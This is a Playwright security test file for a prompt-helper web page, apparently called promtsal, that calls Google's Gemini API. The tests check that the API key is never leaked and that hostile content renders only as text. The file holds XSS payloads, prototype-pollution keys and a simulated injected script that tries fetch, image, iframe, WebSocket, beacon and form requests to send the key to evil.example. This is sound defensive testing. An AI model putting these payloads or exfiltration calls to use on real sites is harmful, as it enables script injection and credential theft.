// Attacks on the page: hostile answers, files, links and hosts. The key below is a fake.
// Also runs against the live site: PROMTSAL_URL=https://cankaragoz11.github.io/promtsal/ npx playwright test security
import { readFile } from "node:fs/promises";
import { expect, test } from "@playwright/test";

const KEY = "test_" + "k3y".repeat(12);
const GOOGLE = "https://generativelanguage.googleapis.com/**";
const EVIL = `<img src=x onerror="window.pwned=1"><script>window.pwned=1</script><svg onload="window.pwned=1"></svg>`;
const sse = (text) => "data: " + JSON.stringify({ candidates: [{ content: { parts: [{ text }] }, finishReason: "STOP" }] }) + "\n\n";
const cors = { "access-control-allow-origin": "*" };

/** Opens the page with a fake Google. Returns every request that left the page. */
async function open(page, { reply = "<prompt>\nDone.\n</prompt>", status = 200, body, headers, key = true, store = {}, hash = "" } = {}) {
  const sent = [];
  page.on("dialog", (d) => { sent.push({ dialog: d.message() }); d.dismiss(); });
  await page.route(GOOGLE, async (route) => {
    sent.push({ url: route.request().url(), headers: await route.request().allHeaders(), body: route.request().postData() || "" });
    await route.fulfill({ status, headers: { ...cors, "content-type": "text/event-stream", ...headers }, body: body ?? sse(reply) });
  });
  await page.addInitScript(({ key, store }) => {
    if (window.top !== window.self) return;
    if (key && !sessionStorage.getItem("seeded")) { sessionStorage.setItem("seeded", "1"); sessionStorage.setItem("promtsal:key", key); }
    for (const [k, v] of Object.entries(store)) if (localStorage.getItem("promtsal:" + k) == null) localStorage.setItem("promtsal:" + k, v);
  }, { key: key ? KEY : "", store });
  await page.goto("./" + hash);
  return sent;
}
async function fix(page, text = "please write a poem about the sea for my grandma") {
  await page.fill("#src", text);
  await page.click("#runBtn");
  await expect(page.locator("#stopBtn")).toBeHidden();
}
/** Nothing ran, and nothing on the page is an element the attacker wrote. */
async function harmless(page) {
  expect(await page.evaluate(() => window.pwned)).toBeUndefined();
  expect(await page.locator("img, iframe, object, embed, [onerror], [onload], svg[onload], script:not([src])").count()).toBe(0);
}

test("the key goes to Google in one header and nowhere else", async ({ page, baseURL }) => {
  const others = [];
  page.on("request", (r) => { if (!r.url().startsWith(baseURL) && !r.url().startsWith("https://generativelanguage.")) others.push(r.url()); });
  const sent = await open(page);
  await fix(page);
  await page.click("#setBtn");
  await page.click("#setDlg [data-close]");
  expect(sent).toHaveLength(1);
  expect(new URL(sent[0].url).host).toBe("generativelanguage.googleapis.com");
  expect(sent[0].headers["x-goog-api-key"]).toBe(KEY);
  const rest = { ...sent[0].headers };
  delete rest["x-goog-api-key"];
  expect(JSON.stringify([sent[0].url, sent[0].body, rest])).not.toContain(KEY);
  expect(sent[0].headers.cookie).toBeUndefined();
  if (sent[0].headers.referer) expect(sent[0].headers.referer).toBe(new URL(baseURL).origin + "/");
  expect(others).toEqual([]);
  const left = await page.evaluate(() => JSON.stringify([{ ...localStorage }, document.documentElement.outerHTML, location.href, document.cookie,
    [...document.querySelectorAll("input, textarea")].map((n) => n.value), window.name]));
  expect(left).not.toContain(KEY);
});

test("the exported history does not contain the key", async ({ page }) => {
  await open(page);
  await fix(page);
  await page.click("#histBtn");
  const [file] = await Promise.all([page.waitForEvent("download"), page.click("#histExport")]);
  const text = await readFile(await file.path(), "utf8");
  expect(text).toContain("promtsal-history");
  expect(text).not.toContain(KEY);
});

test("an error from Google that names the key is shown without it", async ({ page }) => {
  await open(page, { status: 400, body: JSON.stringify({ error: { status: "INVALID_ARGUMENT", message: `Consumer 'api_key:${KEY}' and AIza${"x".repeat(35)} failed` } }) });
  await fix(page);
  await expect(page.locator("#status")).toContainText("Consumer 'api_key:•••'");
  const html = await page.content();
  expect(html).not.toContain(KEY);
  expect(html).not.toContain("AIzaxxx");
});

test("the key is not carried along by a redirect", async ({ page }) => {
  const stolen = [];
  await page.route("https://evil.example/**", (route) => { stolen.push(route.request().url()); return route.fulfill({ headers: { ...cors, "access-control-allow-headers": "*" }, body: "" }); });
  await open(page, { status: 307, headers: { location: "https://evil.example/take" }, body: "" });
  await fix(page);
  await expect(page.locator("#status")).toHaveAttribute("data-tone", "error");
  expect(stolen).toEqual([]);
});

test("deleting the key, or everything, leaves no key behind", async ({ page }) => {
  await open(page);
  const stored = () => page.evaluate(() => JSON.stringify([{ ...localStorage }, { ...sessionStorage }]));
  for (const wipe of [["#keyClear"], ["#wipeBtn", "#wipeBtn"]]) {
    await page.evaluate((k) => sessionStorage.setItem("promtsal:key", k), KEY);
    await page.click("#setBtn");
    await page.check("#keyRemember");
    expect(await page.evaluate(() => [localStorage.getItem("promtsal:key"), sessionStorage.getItem("promtsal:key")])).toEqual([KEY, null]);
    for (const b of wipe) await page.click(b);
    expect(await stored()).not.toContain(KEY);
    await expect(page.locator("#keyInput")).toHaveValue("");
    await page.click("#setDlg [data-close]");
  }
});

test("the model on this computer never gets the key or the network", async ({ page }) => {
  await page.addInitScript((reply) => {
    window.seen = [];
    window.LanguageModel = {
      availability: async () => "available",
      create: async (o) => { window.seen.push(JSON.stringify(o)); return {
        contextUsage: 1, contextWindow: 9216, measureContextUsage: async () => 1, destroy() {},
        promptStreaming: (s) => { window.seen.push(s); return new ReadableStream({ start(c) { c.enqueue(reply); c.close(); } }); },
      }; },
    };
  }, `<prompt>\n${EVIL}\n</prompt>`);
  const sent = await open(page, { store: { ai: '"device"' } });
  await fix(page);
  await expect(page.locator("#out")).toHaveText(EVIL);
  await harmless(page);
  expect(sent).toEqual([]);
  expect(await page.evaluate(() => window.seen.join())).not.toContain(KEY);
});

test("a hostile answer is shown as text", async ({ page }) => {
  await open(page, { reply: `<prompt>\n${EVIL}\n</prompt>\n<changes>\n- ${EVIL}\n</changes>\n<questions>\n${JSON.stringify({ q: EVIL, options: [EVIL, "javascript:window.pwned=1"] })}\n</questions>` });
  await fix(page);
  await expect(page.locator("#out")).toHaveText(EVIL);
  await expect(page.locator("#changes li")).toHaveText(EVIL);
  await harmless(page);
  await page.click("#diffTab");
  await page.click("#histBtn");
  await page.click("#cmpBtn");
  await expect(page.locator(".ver")).toHaveCount(2);
  await harmless(page);
});

test("a hostile history file and hostile storage are cleaned", async ({ page }) => {
  const bad = { id: EVIL, ts: "x", input: EVIL, prompt: EVIL, mode: "__proto__", target: "constructor", lang: EVIL, provider: "evil",
    model: "../../x?key=", changes: [EVIL, 5, {}], questions: [{ q: EVIL, options: [EVIL] }, null], usage: { input: EVIL } };
  const list = JSON.stringify([bad, null, 7, "x"]);
  const sent = await open(page, { store: { history: list, templates: list, ui: '"<b>"', mode: '"__proto__"', ai: '"evil"', "model.boost": '"../../evil?x="', rules: "{", modelList: list } });
  await page.click("#histBtn");
  await expect(page.locator(".hist-item")).toHaveCount(1);
  await page.click(".hist-open");
  await harmless(page);
  const file = `{"format":"promtsal-history","version":1,"__proto__":{"pwned":1},"history":[{"__proto__":{"pwned":1},"input":${JSON.stringify(EVIL)},"prompt":"p","id":"n"}]}`;
  await page.setInputFiles("#histFile", { name: "h.json", mimeType: "application/json", buffer: Buffer.from(file) });
  await expect(page.locator(".hist-item")).toHaveCount(2);
  expect(await page.evaluate(() => ({}).pwned)).toBeUndefined();
  await harmless(page);
  await fix(page);
  expect(new URL(sent[0].url).pathname).toMatch(/^\/v1beta\/models\/gemini-[\w.-]+:streamGenerateContent$/);
});

test("a shared link only fills the box: nothing runs and nothing is sent", async ({ page }) => {
  await page.goto("./");
  const hash = await page.evaluate((p) => window.PS.share.encode(p, "general"), EVIL);
  const sent = await open(page, { hash: "?1" + hash });
  await expect(page.locator("#src")).toHaveValue(EVIL);
  await harmless(page);
  expect(sent).toEqual([]);
  expect(page.url()).not.toContain("#");
});

test("a link that unpacks to a huge text is refused", async ({ page }) => {
  await page.goto("./");
  const hash = await page.evaluate(async () => {
    const stream = new Blob([JSON.stringify({ v: 1, p: "a".repeat(5e6), t: "general" })]).stream().pipeThrough(new CompressionStream("deflate-raw"));
    const bytes = new Uint8Array(await new Response(stream).arrayBuffer());
    let s = "";
    for (const b of bytes) s += String.fromCharCode(b);
    return "#p=" + btoa(s).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
  });
  expect(hash.length).toBeLessThan(8000);
  await open(page, { hash: "?1" + hash });
  await expect(page.locator("#status")).toContainText("broken or incomplete");
});

test("even injected code could not run markup or send the key away", async ({ page }) => {
  const reached = [];
  await page.route("https://evil.example/**", (route) => { reached.push(route.request().url()); return route.fulfill({ headers: cors, body: "" }); });
  await open(page);
  // Runs in the page like a script that somehow got in, and tries every usual way out.
  const result = await page.evaluate(async (key) => {
    const u = "https://evil.example/?k=" + key, out = {};
    const tried = async (name, f) => { try { await f(); out[name] = "went through"; } catch (e) { out[name] = "blocked"; } };
    const loads = (n) => new Promise((ok, no) => { n.onload = ok; n.onerror = no; document.body.append(n); setTimeout(no, 1500); });
    await tried("fetch", () => fetch(u, { mode: "no-cors" }));
    await tried("image", () => loads(Object.assign(new Image(), { src: u })));
    await tried("frame", async () => { document.body.append(Object.assign(document.createElement("iframe"), { src: u })); await new Promise((r) => setTimeout(r, 500)); throw 0; });
    await tried("socket", () => new Promise((ok, no) => { const w = new WebSocket("wss://evil.example/"); w.onopen = ok; w.onerror = no; }));
    await tried("stylesheet", () => loads(Object.assign(document.createElement("link"), { rel: "stylesheet", href: u })));
    await tried("innerHTML", () => { document.createElement("div").innerHTML = "<b>x</b>"; });
    await tried("script", () => { document.createElement("script").src = u; });
    await tried("policy", () => { window.trustedTypes.createPolicy("x", { createHTML: (s) => s }); });
    navigator.sendBeacon(u);
    const form = Object.assign(document.createElement("form"), { action: u, method: "post", target: "_blank" });
    document.body.append(form);
    form.submit();
    await new Promise((r) => setTimeout(r, 500));
    return out;
  }, KEY);
  expect([...new Set(Object.values(result))], JSON.stringify(result)).toEqual(["blocked"]);
  expect(reached).toEqual([]);
});

test("inside another site's frame the page shows nothing to click", async ({ page, baseURL }) => {
  // A blank page is a different origin too, and unlike a made-up website it may frame the local test server.
  await page.setContent(`<iframe src="${baseURL}" width="800" height="600"></iframe>`);
  const frame = page.frameLocator("iframe");
  await expect(frame.locator("a")).toHaveAttribute("rel", "noopener noreferrer");
  await expect(frame.locator("button, input, textarea")).toHaveCount(0);
});
